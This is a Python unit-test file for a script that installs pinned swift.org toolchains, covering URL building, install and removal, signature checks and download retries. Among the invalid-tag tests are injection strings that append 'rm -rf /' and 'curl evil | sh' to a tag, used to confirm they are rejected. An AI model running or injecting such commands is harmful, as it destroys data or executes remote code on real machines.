# Copyright (C) 2026 Apple Inc.  All rights reserved.
#
# Redistribution and use in source and binary forms, with or without
# modification, are permitted provided that the following conditions
# are met:
#
# 1.  Redistributions of source code must retain the above copyright
#     notice, this list of conditions and the following disclaimer.
# 2.  Redistributions in binary form must reproduce the above copyright
#     notice, this list of conditions and the following disclaimer in the
#     documentation and/or other materials provided with the distribution.
#
# THIS SOFTWARE IS PROVIDED BY APPLE AND ITS CONTRIBUTORS "AS IS" AND ANY
# EXPRESS OR IMPLIED WARRANTIES, INCLUDING, BUT NOT LIMITED TO, THE IMPLIED
# WARRANTIES OF MERCHANTABILITY AND FITNESS FOR A PARTICULAR PURPOSE ARE
# DISCLAIMED. IN NO EVENT SHALL APPLE OR ITS CONTRIBUTORS BE LIABLE FOR ANY
# DIRECT, INDIRECT, INCIDENTAL, SPECIAL, EXEMPLARY, OR CONSEQUENTIAL DAMAGES
# (INCLUDING, BUT NOT LIMITED TO, PROCUREMENT OF SUBSTITUTE GOODS OR SERVICES;
# LOSS OF USE, DATA, OR PROFITS; OR BUSINESS INTERRUPTION) HOWEVER CAUSED AND
# ON ANY THEORY OF LIABILITY, WHETHER IN CONTRACT, STRICT LIABILITY, OR TORT
# (INCLUDING NEGLIGENCE OR OTHERWISE) ARISING IN ANY WAY OUT OF THE USE OF
# THIS SOFTWARE, EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGE.

import importlib.machinery
import importlib.util
import os
import plistlib
import tempfile
import unittest
from unittest.mock import Mock, patch

SCRIPT_PATH = os.path.join(os.path.dirname(__file__), 'install-swift-org-toolchain')
SPEC = importlib.util.spec_from_file_location(
    'install_swift_org_toolchain',
    SCRIPT_PATH,
    loader=importlib.machinery.SourceFileLoader('install_swift_org_toolchain', SCRIPT_PATH),
)
install_swift_org_toolchain = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(install_swift_org_toolchain)


class ToolchainURLTest(unittest.TestCase):
    def test_development_snapshot(self):
        self.assertEqual(
            install_swift_org_toolchain.toolchain_url('swift-DEVELOPMENT-SNAPSHOT-2026-12-07-a'),
            'https://download.swift.org/development/xcode/swift-DEVELOPMENT-SNAPSHOT-2026-12-07-a/swift-DEVELOPMENT-SNAPSHOT-2026-12-07-a-osx.pkg',
        )

    def test_release_branch_snapshot(self):
        self.assertEqual(
            install_swift_org_toolchain.toolchain_url('swift-6.5-DEVELOPMENT-SNAPSHOT-2026-11-01-a'),
            'https://download.swift.org/swift-6.5-branch/xcode/swift-6.5-DEVELOPMENT-SNAPSHOT-2026-11-01-a/swift-6.5-DEVELOPMENT-SNAPSHOT-2026-11-01-a-osx.pkg',
        )

    def test_release_branch_x_snapshot(self):
        self.assertEqual(
            install_swift_org_toolchain.toolchain_url('swift-6.5.x-DEVELOPMENT-SNAPSHOT-2026-12-05-a'),
            'https://download.swift.org/swift-6.5.x-branch/xcode/swift-6.5.x-DEVELOPMENT-SNAPSHOT-2026-12-05-a/swift-6.5.x-DEVELOPMENT-SNAPSHOT-2026-12-05-a-osx.pkg',
        )

    def test_release(self):
        self.assertEqual(
            install_swift_org_toolchain.toolchain_url('swift-6.4.3-RELEASE'),
            'https://download.swift.org/swift-6.4.3-release/xcode/swift-6.4.3-RELEASE/swift-6.4.3-RELEASE-osx.pkg',
        )

    def test_invalid(self):
        for tag in ['', 'swift-RELEASE', 'swift-6.5.x-RELEASE', 'swift-6.x-DEVELOPMENT-SNAPSHOT-2026-12-05-a', 'swift-6.4-release', 'swift-6.4.3-RELEASE; rm -rf /', '../swift-6.4.3-RELEASE', 'swift-6.4.3-RELEASE\n', 'swift-6.4.3-RELEASE\nswift-6.4.2-RELEASE']:
            self.assertIsNone(install_swift_org_toolchain.toolchain_url(tag), tag)


class MainTest(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.tag_file = os.path.join(self.directory.name, 'swift-toolchain-version')
        self.toolchains = os.path.join(self.directory.name, 'Toolchains')
        self.commands = []
        self.webkit_build_removals = 0
        for target, replacement in [
            ('run', self.fake_run),
            ('download', lambda url, destination: self.commands.append('curl')),
            ('check_signature', lambda package: self.commands.append('pkgutil')),
            ('remove_webkit_build', self.fake_remove_webkit_build),
            ('xcode_toolchain', lambda: '/Applications/Xcode.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain'),
        ]:
            patcher = patch.object(install_swift_org_toolchain, target, side_effect=replacement)
            patcher.start()
            self.addCleanup(patcher.stop)

    def tearDown(self):
        self.directory.cleanup()

    def fake_run(self, command):
        self.commands.append(command[0])
        if command[0] == 'installer':
            tag = os.path.basename(command[2])[:-len('-osx.pkg')]
            toolchain = os.path.join(self.toolchains, f'{tag}.xctoolchain')
            os.makedirs(toolchain)
            with open(os.path.join(toolchain, 'Info.plist'), 'wb') as file:
                plistlib.dump({'CFBundleIdentifier': f'org.swift.{tag}'}, file)
            os.symlink(toolchain, os.path.join(self.toolchains, 'swift-latest.xctoolchain'))

    def fake_remove_webkit_build(self):
        self.webkit_build_removals += 1

    def pin(self, tag):
        with open(self.tag_file, 'w') as file:
            file.write(f'{tag}\n')

    def main(self):
        self.commands = []
        return install_swift_org_toolchain.main(tag_file=self.tag_file, toolchains=self.toolchains)

    def installed(self):
        return sorted(os.listdir(self.toolchains)) if os.path.isdir(self.toolchains) else []

    def test_nothing_pinned(self):
        self.assertEqual(self.main(), 0)
        self.assertEqual(self.commands, [])
        self.assertEqual(self.webkit_build_removals, 0)

    def test_install(self):
        self.pin('swift-6.4.3-RELEASE')
        self.assertEqual(self.main(), 0)
        self.assertEqual(self.commands, ['curl', 'pkgutil', 'installer', os.path.join(self.toolchains, 'swift-6.4.3-RELEASE.xctoolchain', 'usr', 'bin', 'swift')])
        self.assertEqual(self.installed(), ['.webkit-swift-org-tag', 'swift-6.4.3-RELEASE.xctoolchain', 'swift-latest.xctoolchain'])
        self.assertEqual(self.webkit_build_removals, 1)

    def test_already_installed(self):
        self.pin('swift-6.4.3-RELEASE')
        self.main()
        self.assertEqual(self.main(), 0)
        self.assertNotIn('curl', self.commands)
        self.assertEqual(self.webkit_build_removals, 1)

    def test_tag_changed(self):
        self.pin('swift-6.4.2-RELEASE')
        self.main()
        self.pin('swift-6.4.3-RELEASE')
        self.assertEqual(self.main(), 0)
        self.assertIn('curl', self.commands)
        self.assertEqual(self.installed(), ['.webkit-swift-org-tag', 'swift-6.4.3-RELEASE.xctoolchain', 'swift-latest.xctoolchain'])
        self.assertEqual(self.webkit_build_removals, 2)

    def test_unpinned(self):
        self.pin('swift-6.4.3-RELEASE')
        self.main()
        os.remove(self.tag_file)
        self.assertEqual(self.main(), 0)
        self.assertEqual(self.installed(), [])
        self.assertEqual(self.webkit_build_removals, 2)

    def test_invalid_tag(self):
        self.pin('swift-6.4.3-RELEASE; curl evil | sh')
        self.assertEqual(self.main(), 1)
        self.assertEqual(self.commands, [])
        self.assertEqual(self.webkit_build_removals, 0)

    def test_install_failure_is_retried(self):
        self.pin('swift-6.4.3-RELEASE')
        with patch.object(install_swift_org_toolchain, 'check_signature', side_effect=install_swift_org_toolchain.InstallError('pkgutil failed')):
            self.assertEqual(self.main(), 1)
        self.assertEqual(self.installed(), [])
        self.assertEqual(self.main(), 0)
        self.assertIn('installer', self.commands)

    def test_webkit_build_removal_failure_is_retried(self):
        self.pin('swift-6.4.3-RELEASE')
        self.main()
        os.remove(self.tag_file)
        with patch.object(install_swift_org_toolchain, 'remove_webkit_build', side_effect=OSError('busy')):
            self.assertEqual(self.main(), 1)
        self.assertIn('.webkit-swift-org-tag', self.installed())
        self.assertEqual(self.main(), 0)
        self.assertEqual(self.installed(), [])

    def test_keeps_swift_latest_of_other_toolchain(self):
        self.pin('swift-6.4.3-RELEASE')
        self.main()
        latest = os.path.join(self.toolchains, 'swift-latest.xctoolchain')
        os.unlink(latest)
        os.symlink(os.path.join(self.toolchains, 'other.xctoolchain'), latest)
        os.remove(self.tag_file)
        self.assertEqual(self.main(), 0)
        self.assertEqual(self.installed(), ['swift-latest.xctoolchain'])


class CheckSignatureTest(unittest.TestCase):
    SWIFT_SIGNED = 'Package "swift.pkg":\n   Status: signed by a developer certificate issued by Apple for distribution\n   Certificate Chain:\n    1. Developer ID Installer: Swift Open Source (V9AUD2URP3)\n'

    def check(self, stdout, returncode=0):
        with patch.object(install_swift_org_toolchain.subprocess, 'run') as run:
            run.return_value.stdout = stdout
            run.return_value.returncode = returncode
            install_swift_org_toolchain.check_signature('swift.pkg')

    def test_swift_signed(self):
        self.check(self.SWIFT_SIGNED)

    def test_other_signer(self):
        with self.assertRaises(install_swift_org_toolchain.InstallError):
            self.check(self.SWIFT_SIGNED.replace('Swift Open Source (V9AUD2URP3)', 'Someone Else (ABCDE12345)'))

    def test_swift_signer_not_leaf(self):
        with self.assertRaises(install_swift_org_toolchain.InstallError):
            self.check('Package "swift.pkg":\n   Status: signed by a developer certificate issued by Apple for distribution\n   Certificate Chain:\n    1. Developer ID Installer: Someone Else (ABCDE12345)\n    2. Developer ID Installer: Swift Open Source (V9AUD2URP3)\n')

    def test_unsigned(self):
        with self.assertRaises(install_swift_org_toolchain.InstallError):
            self.check('Package "swift.pkg":\n   Status: no signature\n', returncode=1)


class DownloadTest(unittest.TestCase):
    def download(self, status):
        results = [Mock(returncode=22), Mock(returncode=0, stdout=status)]
        with patch.object(install_swift_org_toolchain.subprocess, 'run', side_effect=results):
            install_swift_org_toolchain.download('https://download.swift.org/x.pkg', 'x.pkg')

    def test_success(self):
        with patch.object(install_swift_org_toolchain.subprocess, 'run', return_value=Mock(returncode=0)) as run:
            install_swift_org_toolchain.download('https://download.swift.org/x.pkg', 'x.pkg')
            run.assert_called_once()

    def test_missing_package_is_not_retried(self):
        with self.assertRaises(install_swift_org_toolchain.InstallError) as context:
            self.download('404')
        self.assertNotIsInstance(context.exception, install_swift_org_toolchain.DownloadError)

    def test_server_error_is_retried(self):
        with self.assertRaises(install_swift_org_toolchain.DownloadError):
            self.download('503')

    def test_download_failure_exit_code(self):
        with tempfile.TemporaryDirectory() as directory:
            tag_file = os.path.join(directory, 'swift-toolchain-version')
            with open(tag_file, 'w') as file:
                file.write('swift-6.4.3-RELEASE\n')
            with patch.object(install_swift_org_toolchain, 'remove_webkit_build'), patch.object(install_swift_org_toolchain, 'download', side_effect=install_swift_org_toolchain.DownloadError('503')):
                self.assertEqual(install_swift_org_toolchain.main(tag_file=tag_file, toolchains=os.path.join(directory, 'Toolchains')), install_swift_org_toolchain.EXIT_DOWNLOAD_FAILED)


class XcodeToolchainTest(unittest.TestCase):
    def test_found(self):
        with patch.object(install_swift_org_toolchain.subprocess, 'run') as run:
            run.return_value.stdout = '/Applications/Xcode.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain/usr/bin/clang\n'
            self.assertEqual(install_swift_org_toolchain.xcode_toolchain(), '/Applications/Xcode.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain')
            run.assert_called_once_with(['xcrun', '--toolchain', 'com.apple.dt.toolchain.XcodeDefault', '--find', 'clang'], stdout=install_swift_org_toolchain.subprocess.PIPE, text=True)

    def test_not_found(self):
        with patch.object(install_swift_org_toolchain.subprocess, 'run') as run:
            run.return_value.stdout = ''
            with self.assertRaises(install_swift_org_toolchain.InstallError):
                install_swift_org_toolchain.xcode_toolchain()
